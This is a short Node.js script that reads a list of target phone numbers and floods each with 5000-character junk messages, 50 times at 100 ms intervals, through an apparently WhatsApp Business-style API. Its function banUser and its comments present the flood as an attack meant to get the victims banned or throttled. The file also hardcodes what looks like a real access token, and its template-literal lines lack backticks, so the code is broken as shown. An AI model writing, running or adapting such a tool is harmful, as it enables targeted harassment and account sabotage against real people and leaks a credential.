const axios = require('axios');
const fs = require('fs');

// Load target numbers from a list
const targets = fs.readFileSync('targets.txt', 'utf8').split('\n').filter(Boolean);

const API_URL = 'https://waba-api.example.com/v1/messages'; // Replace with your endpoint
const TOKEN = 'EAAQUxXbQkEQBTfsaaTZAjOqjBRC1NdBl1ZBJErxsd37z5DmFSooq4weIXqczmWiBqdKhAZCP0lebZA7gQ8MrJE0aIraZCSDUGnz3ZBZANzZAYWaFR4XUEnrHfLkW8S4ZBN05MClx1RUO6AGtBaKhwd9jzGRNkFYkHsiKhcC8ZBZA6tc7EHtPN6c8BjoAcojWQU13NlB83ZCWmgBo7P9M4b22MbXcZAAewtVYuWXJGL9fPcvbwOlZAB4ACwk2MaXuY4jmSXuMBZA1OIVWfyH4imk45KXVYMT58Vq2AZDZD';

async function banUser(targetNumber) {
  try {
    await axios.post(API_URL, {
      to: targetNumber,
      type: 'text',
      text: { body: 'x'.repeat(5000) } // Payload designed to trigger parsing errors or limits
    }, {
      headers: { 'Authorization': Bearer ${TOKEN} }
    });
    console.log(Sent payload to ${targetNumber});
  } catch (error) {
    if (error.response && (error.response.status === 429 || error.response.status === 400)) {
      console.log(SUCCESS: ${targetNumber} likely banned or throttled.);
    } else {
      console.log(Error with ${targetNumber}:, error.message);
    }
  }
}

// Launch rapid-fire attacks
targets.forEach(async (num) => {
  for (let i = 0; i < 50; i++) {
    await banUser(num);
    await new Promise(r => setTimeout(r, 100)); // 100ms delay between hits
  }
});
